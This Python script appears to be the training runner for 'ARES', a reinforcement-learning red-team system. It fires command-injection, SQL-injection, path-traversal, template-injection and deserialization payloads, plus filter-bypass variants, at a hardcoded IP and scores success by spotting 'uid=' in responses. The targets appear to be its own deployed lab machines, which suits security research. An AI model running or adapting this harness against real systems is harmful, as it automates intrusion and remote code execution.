#!/usr/bin/env python3
"""ARES - Overnight Curriculum Training Runner
Systematically trains each specialist through every technique in the curriculum.
Tracks progress, records results, and can resume from checkpoint.

Usage:
  python3 scripts/run_curriculum.py --all                    # Run everything
  python3 scripts/run_curriculum.py --specialist cmdi        # One specialist
  python3 scripts/run_curriculum.py --resume                 # Resume from last checkpoint
  python3 scripts/run_curriculum.py --status                 # Show progress
"""

import argparse
import asyncio
import json
import os
import sys
import time
from pathlib import Path

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.stdout.reconfigure(line_buffering=True)

from engine.exploit_taxonomy import ALL_TECHNIQUES, SPECIALIST_TECHNIQUES, stats as taxonomy_stats
from engine import metrics_db

PROGRESS_FILE = Path('data/curriculum_progress.json')
RESULTS_FILE = Path('data/curriculum_results.json')


def load_progress() -> dict:
    if PROGRESS_FILE.exists():
        try:
            return json.load(open(PROGRESS_FILE))
        except:
            pass
    return {'techniques': {}, 'last_updated': 0, 'total_passed': 0, 'total_mastered': 0}


def save_progress(progress: dict):
    PROGRESS_FILE.parent.mkdir(parents=True, exist_ok=True)
    progress['last_updated'] = time.time()
    with open(PROGRESS_FILE, 'w') as f:
        json.dump(progress, f, indent=2)


def load_results() -> list:
    if RESULTS_FILE.exists():
        try:
            return json.load(open(RESULTS_FILE))
        except:
            pass
    return []


def save_results(results: list):
    RESULTS_FILE.parent.mkdir(parents=True, exist_ok=True)
    with open(RESULTS_FILE, 'w') as f:
        json.dump(results[-1000:], f, indent=2)


def show_status():
    progress = load_progress()
    tax = taxonomy_stats()

    print(f'\n\033[91m{"="*65}\033[0m')
    print(f'\033[97m  ARES CURRICULUM STATUS\033[0m')
    print(f'\033[91m{"="*65}\033[0m')
    print(f'  Total techniques: {tax["total_techniques"]}')
    print(f'  Total payloads:   {tax["total_payloads"]}')
    print(f'  Total CVEs:       {tax["total_cves"]}')

    total_passed = 0
    total_mastered = 0
    total_techniques = 0

    print(f'\n  Per specialist:')
    for sid, data in sorted(tax['per_specialist'].items()):
        n_tech = data['techniques']
        total_techniques += n_tech
        passed = sum(1 for tid, info in progress.get('techniques', {}).items()
                     if tid.startswith(sid + '.') and info.get('status') in ('PASSED', 'MASTERED'))
        mastered = sum(1 for tid, info in progress.get('techniques', {}).items()
                       if tid.startswith(sid + '.') and info.get('status') == 'MASTERED')
        total_passed += passed
        total_mastered += mastered

        bar_len = 30
        pct = passed / max(1, n_tech)
        filled = int(bar_len * pct)
        bar = '\033[92m' + '█' * filled + '\033[90m' + '░' * (bar_len - filled) + '\033[0m'
        print(f'    {sid:6s}: {bar} {passed:3d}/{n_tech:3d} ({pct*100:5.1f}%) [{mastered} mastered]')

    print(f'\n  Overall: {total_passed}/{total_techniques} passed, {total_mastered} mastered')

    if progress.get('last_updated'):
        import datetime
        dt = datetime.datetime.fromtimestamp(progress['last_updated'])
        print(f'  Last updated: {dt.strftime("%Y-%m-%d %H:%M:%S")}')

    print(f'\033[91m{"="*65}\033[0m\n')


async def discover_endpoints(target, port):
    """Discover live endpoints on the target for curriculum training."""
    from tools.red.web_exploit import _http_request
    endpoints = [
        '/', '/cgi-bin/', '/cgi-bin/health', '/cgi-bin/status',
        '/cgi-bin/admin_panel', '/cgi-bin/nettools', '/cgi-bin/.debug',
        '/ping.php', '/lookup.php', '/page.php', '/view.php', '/api.php',
        '/status.php', '/info.php', '/index.php',
        '/admin/', '/.backup/', '/uploads/', '/flag.txt',
        '/.backup/config.php.bak', '/robots.txt',
    ]
    live = {}
    for ep in endpoints:
        try:
            st, body, _ = await _http_request(target, port, ep, timeout=3)
            if st == 200 and len(body) > 10:
                live[ep] = body[:300]
        except:
            pass
    return live


async def train_technique(technique, target, port, meta, distiller, progress, live_endpoints=None):
    """Train one technique against the live target.

    Discovers real endpoints, sends real payloads, and updates
    both the DQN neural network and the legacy Q-table based
    on actual server responses. A technique PASSES when we
    achieve RCE with at least one of its payloads.
    """
    from agents.red_team.specialist_base import AttackContext
    from tools.red.web_exploit import _http_request
    from engine.exploit_evolution import score_response
    import urllib.parse

    tid = technique.id
    spec = meta.specialists.get(technique.specialist)
    if not spec:
        return False

    print(f'    Training {tid}: {technique.name}...', flush=True)

    # Use pre-discovered endpoints or discover now
    if live_endpoints is None:
        live_endpoints = await discover_endpoints(target, port)

    # Filter to endpoints likely relevant to this specialist
    # CGI endpoints for cmdi, .php for path/ssti/deser, api for deser/auth
    relevant_eps = list(live_endpoints.keys())
    if technique.specialist == 'cmdi':
        relevant_eps = [e for e in relevant_eps if 'cgi-bin' in e or '.php' in e] or relevant_eps[:5]
    elif technique.specialist == 'path':
        relevant_eps = [e for e in relevant_eps if '.php' in e] or relevant_eps[:5]
    elif technique.specialist == 'sqli':
        relevant_eps = [e for e in relevant_eps if '.php' in e or 'api' in e] or relevant_eps[:5]
    elif technique.specialist == 'ssti':
        relevant_eps = [e for e in relevant_eps if '.php' in e or 'view' in e or 'page' in e] or relevant_eps[:5]
    elif technique.specialist == 'deser':
        relevant_eps = [e for e in relevant_eps if 'api' in e or '.php' in e] or relevant_eps[:5]

    # Build context for neural Q-learner
    ctx = AttackContext(target=target, port=port, endpoints=relevant_eps)

    # Smart param selection based on specialist type
    if technique.specialist == 'cmdi':
        params = ['cmd', 'c', 'exec', 'command', 'host', 'target', 'action', 'check', 'do']
    elif technique.specialist == 'sqli':
        params = ['id', 'user', 'search', 'q', 'query', 'name', 'cat', 'order']
    elif technique.specialist == 'path':
        params = ['file', 'path', 'page', 'p', 'template', 'include', 'doc', 'view']
    elif technique.specialist == 'ssti':
        params = ['name', 'template', 'input', 'q', 'search', 'msg', 'text']
    elif technique.specialist == 'deser':
        params = ['data', 'payload', 'object', 'input', 'action']
    elif technique.specialist == 'auth':
        params = ['auth', 'token', 'key', 'role', 'admin', 'user', 'login']
    else:
        params = ['cmd', 'c', 'exec', 'action', 'input', 'target']

    successes = 0
    attempts = 0

    # ── Test each payload for this technique ──
    for payload in technique.payloads[:10]:
        if not payload:
            continue
        attempts += 1

        for ep in relevant_eps[:5]:
            for param in params[:5]:
                try:
                    enc = urllib.parse.quote(payload)
                    st, body, _ = await _http_request(target, port, f'{ep}?{param}={enc}', timeout=5)
                    rce = 'uid=' in body and 'gid=' in body
                    fitness = score_response(st, body)

                    # Update BOTH neural DQN and legacy Q-table
                    state = spec.get_specialist_state_key(ctx)
                    reward = 10.0 if rce else fitness * 5 - 1
                    # Neural DQN update
                    spec.neural_q.update(state, technique.category, reward, state,
                                         done=rce, context={'endpoints': relevant_eps})
                    # Legacy Q-table update
                    spec.update_q_value(state, technique.category, reward, state)

                    if rce:
                        successes += 1
                        print(f'      \033[92m✓ RCE with payload on {ep}?{param}=\033[0m', flush=True)
                        break
                    elif fitness > 0.3:
                        print(f'      \033[93m~ Partial ({fitness:.1f}) on {ep}?{param}=\033[0m', flush=True)
                except:
                    pass
            if successes > 0:
                break

    # ── Test bypass variants ──
    for defense, bypasses in technique.bypasses.items():
        if successes > 0:
            break
        for bypass_payload in bypasses[:3]:
            attempts += 1
            for ep in relevant_eps[:3]:
                for param in params[:3]:
                    try:
                        enc = urllib.parse.quote(bypass_payload)
                        st, body, _ = await _http_request(target, port, f'{ep}?{param}={enc}', timeout=5)
                        rce = 'uid=' in body and 'gid=' in body
                        fitness = score_response(st, body)

                        state = spec.get_specialist_state_key(ctx)
                        reward = 10.0 if rce else fitness * 5 - 1
                        spec.neural_q.update(state, technique.category, reward, state,
                                             done=rce, context={'endpoints': relevant_eps})
                        spec.update_q_value(state, technique.category, reward, state)

                        if rce:
                            successes += 1
                            print(f'      \033[92m✓ RCE with bypass ({defense}) on {ep}?{param}=\033[0m', flush=True)
                            break
                    except:
                        pass
                if successes > 0:
                    break
            if successes > 0:
                break

    # ── Record result ──
    status = 'PASSED' if successes >= 1 else 'TRAINING'
    progress['techniques'][tid] = {
        'status': status,
        'attempts': attempts,
        'successes': successes,
        'last_tested': time.time(),
        'specialist': technique.specialist,
        'difficulty': technique.difficulty,
    }

    icon = '✓' if status == 'PASSED' else '✗'
    color = '92' if status == 'PASSED' else '91'
    print(f'    \033[{color}m  {icon} {tid}: {status} ({successes}/{attempts})\033[0m', flush=True)

    return status == 'PASSED'


async def run_curriculum(specialist_filter=None, resume=False, target='44.222.186.39', port=80):
    """Run the full curriculum training pipeline."""
    from agents.red_team.meta_coordinator import MetaCoordinator
    from engine.distillation import Distiller
    from pathlib import Path

    meta = MetaCoordinator()
    distiller = Distiller()
    progress = load_progress()
    results = load_results()

    # Filter techniques
    techniques = ALL_TECHNIQUES
    if specialist_filter:
        techniques = [t for t in techniques if t.specialist == specialist_filter]

    # Sort by difficulty
    techniques.sort(key=lambda t: (t.difficulty, t.id))

    # Skip already passed if resuming
    if resume:
        techniques = [t for t in techniques
                      if progress.get('techniques', {}).get(t.id, {}).get('status') not in ('PASSED', 'MASTERED')]

    total = len(techniques)
    passed = sum(1 for t in ALL_TECHNIQUES
                 if progress.get('techniques', {}).get(t.id, {}).get('status') in ('PASSED', 'MASTERED'))

    print(f'\n\033[91m{"="*65}\033[0m', flush=True)
    print(f'\033[97m  ARES CURRICULUM TRAINING\033[0m', flush=True)
    print(f'\033[91m{"="*65}\033[0m', flush=True)
    print(f'  Target: {target}:{port}', flush=True)
    print(f'  Techniques to train: {total}', flush=True)
    print(f'  Already passed: {passed}/{len(ALL_TECHNIQUES)}', flush=True)
    if specialist_filter:
        print(f'  Specialist: {specialist_filter}', flush=True)
    print(f'\033[91m{"="*65}\033[0m\n', flush=True)

    session_passed = 0
    session_failed = 0
    start_time = time.time()

    # ── Map specialist domains to target difficulty levels ──
    # Each specialist needs a target that has its type of vulnerability.
    # We deploy the right target before training each specialist's techniques.
    SPECIALIST_TO_TARGET = {
        'cmdi': 'easy',          # Direct command injection on /cgi-bin/health
        'sqli': 'mysql',         # MySQL target for SQLi techniques
        'path': 'php_hard',      # PHP LFI target for path traversal
        'ssti': 'php_medium',    # PHP with possible injection
        'deser': 'php_insane',   # PHP deserialization target
        'auth': 'medium',        # Auth bypass on /cgi-bin/admin_panel
        'brute': 'redis',        # Redis/FTP/MySQL service exploits
    }

    # Group by specialist
    by_specialist = {}
    for t in techniques:
        by_specialist.setdefault(t.specialist, []).append(t)

    for sid, techs in sorted(by_specialist.items()):
        print(f'\n  \033[96m▶ {sid.upper()} SPECIALIST ({len(techs)} techniques)\033[0m', flush=True)
        print(f'  {"─"*55}', flush=True)

        # Deploy the right target for this specialist
        target_level = SPECIALIST_TO_TARGET.get(sid, 'easy')
        print(f'  \033[90mDeploying {target_level} target for {sid}...\033[0m', flush=True)
        try:
            import subprocess
            subprocess.run(
                ['python3', 'data/target_levels.py', target_level],
                capture_output=True, timeout=45, cwd=str(Path(__file__).parent.parent)
            )
            await asyncio.sleep(3)  # Let target settle
        except Exception as e:
            print(f'  \033[91mDeploy failed: {e}\033[0m', flush=True)

        # Discover endpoints on the deployed target
        live_endpoints = await discover_endpoints(target, port)
        print(f'  \033[90mFound {len(live_endpoints)} live endpoints\033[0m', flush=True)

        for i, technique in enumerate(techs):
            result = await train_technique(
                technique, target, port, meta, distiller, progress,
                live_endpoints=live_endpoints
            )
            if result:
                session_passed += 1
            else:
                session_failed += 1

            # Save progress every 5 techniques
            if (i + 1) % 5 == 0:
                save_progress(progress)
                # Save neural DQN models
                for s_id, spec in meta.specialists.items():
                    spec.save_model()
                # Also save legacy Q-tables for compatibility
                model_data = {'meta_q_table': meta.q_table, 'specialists': {}}
                for s_id, spec in meta.specialists.items():
                    model_data['specialists'][s_id] = {
                        'q_table': spec.q_table, 'epsilon': spec.epsilon,
                    }
                Path('data/models').mkdir(parents=True, exist_ok=True)
                with open('data/models/specialist_qtables.json', 'w') as f:
                    json.dump(model_data, f, indent=2)

    # Final save
    save_progress(progress)
    elapsed = time.time() - start_time

    # Record session result
    results.append({
        'timestamp': time.time(),
        'elapsed': elapsed,
        'passed': session_passed,
        'failed': session_failed,
        'total_passed': sum(1 for t in progress.get('techniques', {}).values()
                            if t.get('status') in ('PASSED', 'MASTERED')),
        'total_techniques': len(ALL_TECHNIQUES),
    })
    save_results(results)

    # Summary
    total_passed = sum(1 for t in progress.get('techniques', {}).values()
                       if t.get('status') in ('PASSED', 'MASTERED'))

    print(f'\n\033[91m{"="*65}\033[0m', flush=True)
    print(f'\033[97m  SESSION COMPLETE\033[0m', flush=True)
    print(f'\033[91m{"="*65}\033[0m', flush=True)
    print(f'  Duration: {elapsed/60:.1f} minutes', flush=True)
    print(f'  This session: {session_passed} passed, {session_failed} failed', flush=True)
    print(f'  Overall: {total_passed}/{len(ALL_TECHNIQUES)} techniques passed', flush=True)
    print(f'\033[91m{"="*65}\033[0m\n', flush=True)


def main():
    parser = argparse.ArgumentParser(description='ARES Curriculum Training')
    parser.add_argument('--all', action='store_true', help='Train all techniques')
    parser.add_argument('--specialist', type=str, help='Train specific specialist (cmdi/sqli/path/ssti/deser/auth/brute)')
    parser.add_argument('--resume', action='store_true', help='Resume from last checkpoint')
    parser.add_argument('--status', action='store_true', help='Show curriculum progress')
    parser.add_argument('--target', type=str, default='44.222.186.39', help='Target IP')
    parser.add_argument('--port', type=int, default=80, help='Target port')
    args = parser.parse_args()

    if args.status:
        show_status()
        return

    if not args.all and not args.specialist:
        parser.print_help()
        print('\nExamples:')
        print('  python3 scripts/run_curriculum.py --status')
        print('  python3 scripts/run_curriculum.py --all --resume')
        print('  python3 scripts/run_curriculum.py --specialist cmdi')
        return

    asyncio.run(run_curriculum(
        specialist_filter=args.specialist,
        resume=args.resume,
        target=args.target,
        port=args.port,
    ))


if __name__ == '__main__':
    main()
